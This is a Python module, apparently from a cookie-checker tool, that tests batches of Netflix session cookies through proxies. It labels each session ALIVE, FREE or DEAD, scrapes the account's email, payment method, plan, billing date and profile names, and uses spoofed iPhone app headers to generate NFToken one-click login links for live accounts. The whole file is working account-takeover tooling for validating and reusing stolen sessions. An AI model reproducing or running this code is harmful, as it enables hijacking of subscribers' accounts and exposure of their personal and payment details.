"""Netflix: session validation, account details, NFToken one-click links."""
from __future__ import annotations

import asyncio
import json
import re
import time
from typing import Any, Optional

import aiohttp

from .models import Bundle, CheckResult

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)

ACCOUNT_URLS = (
    "https://www.netflix.com/account/membership",
    "https://www.netflix.com/YourAccount",
)

NFTOKEN_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

NFTOKEN_PARAMS = {
    "appVersion": "15.48.1",
    "config": (
        '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false",'
        '"cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true",'
        '"addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false",'
        '"homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true",'
        '"trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false",'
        '"bypassContextualAssetsEnabled":"false","roarEnabled":"false",'
        '"useSeason1AltLabelEnabled":"false",'
        '"disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],'
        '"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true",'
        '"kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true",'
        '"contentWarningEnabled":"true","videosInPopularGamesEnabled":"true",'
        '"avifFormatEnabled":"false","sharksEnabled":"true"}'
    ),
    "device_type": "NFAPPL-02-",
    "esn": (
        "NFAPPL-02-IPHONE8%3D1-PXA-"
        "02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200"
    ),
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": (
        "NFAPPL-02-IPHONE8=1-PXA-"
        "02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200"
    ),
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

# --------------------------------------------------------------------------- #
# helpers
# --------------------------------------------------------------------------- #
def _find(text: str, patterns: list[str], flags: int = 0) -> Optional[str]:
    for pattern in patterns:
        match = re.search(pattern, text, flags)
        if match:
            return match.group(1)
    return None


def _find_bool(text: str, patterns: list[str]) -> Optional[bool]:
    value = _find(text, patterns, re.IGNORECASE)
    if value is None:
        return None
    return value.strip().lower() == "true"


def _balanced_json(text: str, anchor: str) -> Optional[dict[str, Any]]:
    """Grab the JSON object assigned after `anchor = `."""
    index = text.find(anchor)
    if index == -1:
        return None
    start = text.find("{", index)
    if start == -1:
        return None
    depth, in_str, escape = 0, False, False
    for pos in range(start, min(len(text), start + 4_000_000)):
        ch = text[pos]
        if in_str:
            if escape:
                escape = False
            elif ch == "\\":
                escape = True
            elif ch == '"':
                in_str = False
            continue
        if ch == '"':
            in_str = True
        elif ch == "{":
            depth += 1
        elif ch == "}":
            depth -= 1
            if depth == 0:
                blob = text[start : pos + 1]
                try:
                    return json.loads(blob)
                except Exception:
                    return None
    return None


def _walk(node: Any, wanted: str) -> Any:
    """Depth-first search for the first dict key named `wanted`."""
    if isinstance(node, dict):
        if wanted in node:
            return node[wanted]
        for value in node.values():
            found = _walk(value, wanted)
            if found is not None:
                return found
    elif isinstance(node, list):
        for value in node:
            found = _walk(value, wanted)
            if found is not None:
                return found
    return None


def _field(container: Any, name: str) -> Any:
    """Netflix wraps scalars as {"fieldType": "...", "value": ...}."""
    value = _walk(container, name)
    if isinstance(value, dict):
        return value.get("value")
    return value


def parse_account_page(text: str) -> dict[str, Any]:
    info: dict[str, Any] = {}

    ctx = _balanced_json(text, "netflix.reactContext") or _balanced_json(text, "reactContext")
    if isinstance(ctx, dict):
        models = ctx.get("models") or {}
        for key in (
            "emailAddress",
            "email",
            "userGuid",
            "countryOfSignup",
            "currentCountry",
            "memberSince",
            "nextBillingDate",
            "membershipStatus",
            "localizedPlanName",
            "videoQuality",
            "maxStreams",
            "formattedPlanPrice",
            "paymentMethod",
            "holdStatus",
            "showExtraMemberSection",
        ):
            value = _field(models, key)
            if value not in (None, "", [], {}):
                info[key] = value
        profiles = _walk(models, "profiles")
        if isinstance(profiles, list):
            names = []
            for p in profiles:
                if isinstance(p, dict):
                    name = p.get("name") or p.get("profileName")
                    if isinstance(name, dict):
                        name = name.get("value")
                    if name:
                        names.append(str(name))
            if names:
                info.setdefault("profiles", names)

    info.setdefault(
        "emailAddress",
        _find(
            text,
            [
                r'"emailAddress"\s*:\s*"([^"]+)"',
                r'"email"\s*:\s*"([^"]+)"',
                r'"loginId"\s*:\s*"([^"]+)"',
            ],
        ),
    )
    info.setdefault(
        "userGuid",
        _find(text, [r'"userGuid"\s*:\s*"([^"]+)"', r'"userGuid":\s*"([^"]+)"']),
    )
    info.setdefault(
        "countryOfSignup",
        _find(text, [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup"\s*:\s*"([^"]+)"']),
    )
    info.setdefault("memberSince", _find(text, [r'"memberSince"\s*:\s*"([^"]+)"']))
    info.setdefault(
        "nextBillingDate",
        _find(
            text,
            [
                r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T',
                r'"nextBillingDate"\s*:\s*"([^"]+)"',
            ],
        ),
    )
    info.setdefault("membershipStatus", _find(text, [r'"membershipStatus"\s*:\s*"([^"]+)"']))
    info.setdefault(
        "localizedPlanName",
        _find(
            text,
            [
                r'localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"localizedPlanName"\s*:\s*"([^"]+)"',
                r'"planName"\s*:\s*"([^"]+)"',
                r'"currentPlan"\s*:\s*\{[\s\S]{0,400}?"name"\s*:\s*"([^"]+)"',
            ],
        ),
    )
    info.setdefault(
        "videoQuality",
        _find(text, [r'videoQuality"\s*:\s*\{[^}]*"value"\s*:\s*"([^"]+)"', r'"videoQuality"\s*:\s*"([^"]+)"']),
    )
    info.setdefault("maxStreams", _find(text, [r'maxStreams"\s*:\s*\{[^}]*"value"\s*:\s*([0-9]+)']))
    info.setdefault(
        "formattedPlanPrice",
        _find(
            text,
            [
                r'"formattedPlanPrice"\s*:\s*"([^"]+)"',
                r'"formattedPrice"\s*:\s*"([^"]+)"',
                r'"planPriceDisplay"\s*:\s*"([^"]+)"',
            ],
        ),
    )
    info.setdefault(
        "paymentMethod",
        _find(text, [r'"paymentMethod"\s*:\s*\{[^}]*"value"\s*:\s*"([^"]+)"', r'"paymentType"\s*:\s*"([^"]+)"']),
    )
    info.setdefault(
        "profiles",
        [
            m
            for m in re.findall(r'"profileName"\s*:\s*"([^"]+)"', text)[:10]
        ]
        or None,
    )

    hold = _find_bool(text, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)'])
    if hold is not None:
        info["holdStatus"] = hold

    return {k: v for k, v in info.items() if v not in (None, "", [], {})}


LOGIN_MARKERS = (
    '"isLoggedIn":false',
    "INVALID_SESSION",
    "Sorry, we can't find your account",
    "This account is no longer a member",
)


def is_login_redirect(url: str, body: str) -> bool:
    if "/login" in url.lower():
        return True
    lowered = body.lower()
    return any(marker.lower() in lowered for marker in LOGIN_MARKERS)


def normalize_plan(name: Optional[str]) -> Optional[str]:
    if not name:
        return None
    cleaned = name.strip()
    key = cleaned.lower()
    if "premium" in key:
        return "Premium"
    if "standard" in key and "ads" in key:
        return "Standard with Ads"
    if "standard" in key:
        return "Standard"
    if "basic" in key:
        return "Basic"
    if "mobile" in key:
        return "Mobile"
    if "free" in key:
        return "Free"
    return cleaned


# --------------------------------------------------------------------------- #
# provider
# --------------------------------------------------------------------------- #
class NetflixProvider:
    service = "netflix"

    def __init__(self, timeout: int = 25, generate_nftoken: bool = True, nftoken_for_free: bool = False):
        self.timeout = timeout
        self.generate_nftoken = generate_nftoken
        self.nftoken_for_free = nftoken_for_free

    def _headers(self, bundle: Bundle) -> dict[str, str]:
        return {
            "User-Agent": UA,
            "Accept": "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": bundle.header(),
            "Upgrade-Insecure-Requests": "1",
        }

    async def check(
        self, session: aiohttp.ClientSession, bundle: Bundle, proxy: Optional[str] = None
    ) -> CheckResult:
        started = time.monotonic()
        result = CheckResult(service=self.service, bundle=bundle)

        auth = bundle.get("NetflixId")
        if not auth:
            result.status = "ERROR"
            result.reason = "no NetflixId cookie"
            return result

        info: dict[str, Any] = {}
        last_status: Optional[int] = None
        redirected_to_login = False
        body_sample = ""

        for url in ACCOUNT_URLS:
            try:
                async with session.get(
                    url,
                    headers=self._headers(bundle),
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=True,
                    ssl=False,
                    proxy=proxy,
                ) as response:
                    last_status = response.status
                    body = await response.text(errors="ignore")
                    final_url = str(response.url)
            except asyncio.TimeoutError:
                result.status = "ERROR"
                result.reason = "timeout"
                result.latency_ms = int((time.monotonic() - started) * 1000)
                return result
            except aiohttp.ClientError as exc:
                result.status = "ERROR"
                result.reason = f"network: {type(exc).__name__}"
                result.latency_ms = int((time.monotonic() - started) * 1000)
                return result

            body_sample = body
            if is_login_redirect(final_url, body):
                redirected_to_login = True
                continue
            if last_status in (401, 403):
                continue

            info = parse_account_page(body)
            if info:
                break

        result.http_status = last_status
        result.latency_ms = int((time.monotonic() - started) * 1000)

        if redirected_to_login and not info:
            result.status = "DEAD"
            result.reason = "session expired (redirected to login)"
            return result

        if not info:
            if last_status == 429:
                result.status = "ERROR"
                result.reason = "rate limited (429)"
            elif last_status in (401, 403):
                result.status = "DEAD"
                result.reason = f"http {last_status}"
            elif last_status and last_status >= 500:
                result.status = "ERROR"
                result.reason = f"http {last_status}"
            else:
                result.status = "DEAD"
                result.reason = "no session data on account page"
            return result

        result.email = info.get("emailAddress")
        result.user_guid = info.get("userGuid")
        result.country = info.get("countryOfSignup")
        result.plan = normalize_plan(info.get("localizedPlanName"))
        result.profiles = ", ".join(info["profiles"]) if info.get("profiles") else None
        result.profile_count = len(info["profiles"]) if info.get("profiles") else None
        result.next_billing = info.get("nextBillingDate")
        result.member_since = info.get("memberSince")
        result.max_streams = str(info["maxStreams"]) if info.get("maxStreams") else None
        result.quality = info.get("videoQuality")
        result.price = info.get("formattedPlanPrice")
        result.payment = str(info["paymentMethod"]) if info.get("paymentMethod") else None
        result.hold = "Yes" if info.get("holdStatus") is True else ("No" if info.get("holdStatus") is False else None)
        result.extra_members = (
            "Yes" if info.get("showExtraMemberSection") is True else None
        )

        status_value = str(info.get("membershipStatus") or "").upper()
        subscribed = "CURRENT_MEMBER" in status_value or bool(result.plan and result.plan != "Free")

        if subscribed:
            result.status = "ALIVE"
            result.reason = "active membership"
        else:
            result.status = "FREE"
            result.reason = "valid session, no paid plan"

        if self.generate_nftoken and (subscribed or self.nftoken_for_free):
            token, expires = await self.create_nftoken(session, bundle, proxy)
            result.nftoken = token
            result.nftoken_expires = expires

        return result

    async def create_nftoken(
        self,
        session: aiohttp.ClientSession,
        bundle: Bundle,
        proxy: Optional[str] = None,
    ) -> tuple[Optional[str], Optional[int]]:
        netflix_id = bundle.get("NetflixId")
        if not netflix_id:
            return None, None

        headers = dict(NFTOKEN_HEADERS)
        headers["Cookie"] = f"NetflixId={netflix_id}"

        for _ in range(2):
            try:
                async with session.get(
                    NFTOKEN_URL,
                    params=NFTOKEN_PARAMS,
                    headers=headers,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ssl=False,
                    proxy=proxy,
                ) as response:
                    if response.status != 200:
                        continue
                    data = await response.json(content_type=None)
            except Exception:
                continue

            token_data = (
                ((data.get("value") or {}).get("account") or {}).get("token") or {}
            ).get("default") or {}
            token = token_data.get("token")
            expires = token_data.get("expires")
            if token:
                if isinstance(expires, (int, float)) and expires > 10**12:
                    expires = int(expires) // 1000
                return str(token), (int(expires) if expires else None)
        return None, None
